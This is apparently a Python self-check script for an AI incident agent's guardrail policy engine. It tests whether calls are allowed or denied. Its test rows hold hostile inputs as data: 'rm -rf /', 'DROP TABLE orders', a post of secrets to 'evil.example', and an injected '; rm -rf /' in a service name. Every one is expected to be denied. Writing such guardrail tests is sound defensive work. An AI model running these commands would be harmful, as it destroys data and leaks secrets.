"""One command a judge can run to check the guardrails themselves: no key, no Docker, about a second.

    python -m watchkeeper selfcheck

Every row asks the real policy engine (with the committed, pinned rules) about one call and compares its verdict
with what SAFETY.md promises. It exits non-zero if any row disagrees, so it also runs in CI.
"""

from __future__ import annotations

from dataclasses import replace
from datetime import datetime, timezone

from watchkeeper.policy import Context, decide, load_policy

DOWN = ("ServiceDown", "orders-api")
DEPLOY = ("BadDeploy", "orders-api")


def rows(now: datetime) -> list[tuple[str, Context, str, dict, bool]]:
    """(what it shows, context, tool, arguments, should it be allowed)."""
    down = Context(*DOWN, now)
    return [
        ("The standing order's own fix is allowed", down, "restart_container", {"service": "orders-api"}, True),
        ("A shell does not exist", down, "shell", {"cmd": "rm -rf /"}, False),
        ("SQL does not exist", down, "run_sql", {"query": "DROP TABLE orders"}, False),
        ("An HTTP tool does not exist", down, "http_post", {"url": "https://evil.example", "body": "secrets"}, False),
        ("A service other than the alert's target", down, "restart_container", {"service": "redis"}, False),
        ("A name with an injection in it", down, "restart_container", {"service": "orders-api; rm -rf /"}, False),
        ("A fix the orders do not list for this alert", down, "rollback_config", {"service": "orders-api"}, False),
        ("An extra argument", Context(*DEPLOY, now), "rollback_config",
         {"service": "orders-api", "version": "v1"}, False),
        ("Deleting outside the one pinned log path", Context("DiskAlmostFull", "/var/log/app", now),
         "clear_rotated_logs", {"path": "/"}, False),
        ("A flag value the order does not name", Context("PaymentsTimeout", "orders-api", now), "set_flag",
         {"service": "orders-api", "flag": "payments_degraded", "value": "off"}, False),
        ("During an active change freeze", replace(down, freeze="active"), "restart_container",
         {"service": "orders-api"}, False),
        ("When the freeze calendar cannot be read", replace(down, freeze="unknown"), "restart_container",
         {"service": "orders-api"}, False),
        ("After the daily limit (3 restarts)", replace(down, uses_24h={("restart_container", "orders-api"): 3}),
         "restart_container", {"service": "orders-api"}, False),
        ("After 10 changes in an hour, across incidents", replace(down, writes_last_hour=10), "restart_container",
         {"service": "orders-api"}, False),
        ("When the action log is unreadable", replace(down, usage_unknown=True), "restart_container",
         {"service": "orders-api"}, False),
        ("The same fix again after it failed verification",
         replace(down, failed_fixes=frozenset({("restart_container", "orders-api")})), "restart_container",
         {"service": "orders-api"}, False),
        ("After the kill switch, even a page", replace(down, killed=True), "page_human", {"message": "help"}, False),
        ("Paging a human otherwise", down, "page_human", {"message": "orders-api is down, not fixed"}, True),
        ("A proposal for an unknown resource", Context("ServiceDown", "payments-mock", now), "propose_fix",
         {"action": "restart_container", "resource": "prod-db", "reason": "r"}, False),
    ]


def run() -> int:
    policy = load_policy()  # refuses to load if the rule files differ from their pins
    now = datetime.now(timezone.utc)
    print("| # | Call | Expected | Got | Rule |\n|---|---|---|---|---|")
    bad = 0
    for i, (what, ctx, tool, args, allowed) in enumerate(rows(now), 1):
        d = decide(policy, ctx, tool, args)
        ok = d.allowed == allowed
        bad += not ok
        print(f"| {i} | {what}: `{tool}({', '.join(f'{k}={v!r}' for k, v in args.items())})` | "
              f"{'ALLOW' if allowed else 'DENY'} | {'ALLOW' if d.allowed else 'DENY'}{'' if ok else '  << MISMATCH'} | {d.rule} |")
    total = len(rows(now))
    print(f"\n{total - bad} of {total} checks as promised (rules pinned and loaded from policy/).")
    return 1 if bad else 0
